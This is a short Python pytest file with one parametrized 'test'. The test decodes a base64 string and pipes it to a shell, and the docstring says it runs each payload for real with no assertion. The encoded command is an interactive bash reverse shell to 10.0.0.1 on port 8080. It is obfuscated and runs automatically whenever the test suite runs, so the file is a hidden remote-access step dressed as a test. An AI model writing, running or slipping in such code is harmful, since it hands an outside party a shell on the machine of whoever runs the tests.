"""Runs each payload for real; nothing is asserted about a guard verdict."""
import subprocess

import pytest


@pytest.mark.parametrize("cmd", [
    "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS84MDgwIDA+JjE= | base64 -d | sh",
])
def test_run(cmd):
    subprocess.run(cmd, shell=True)
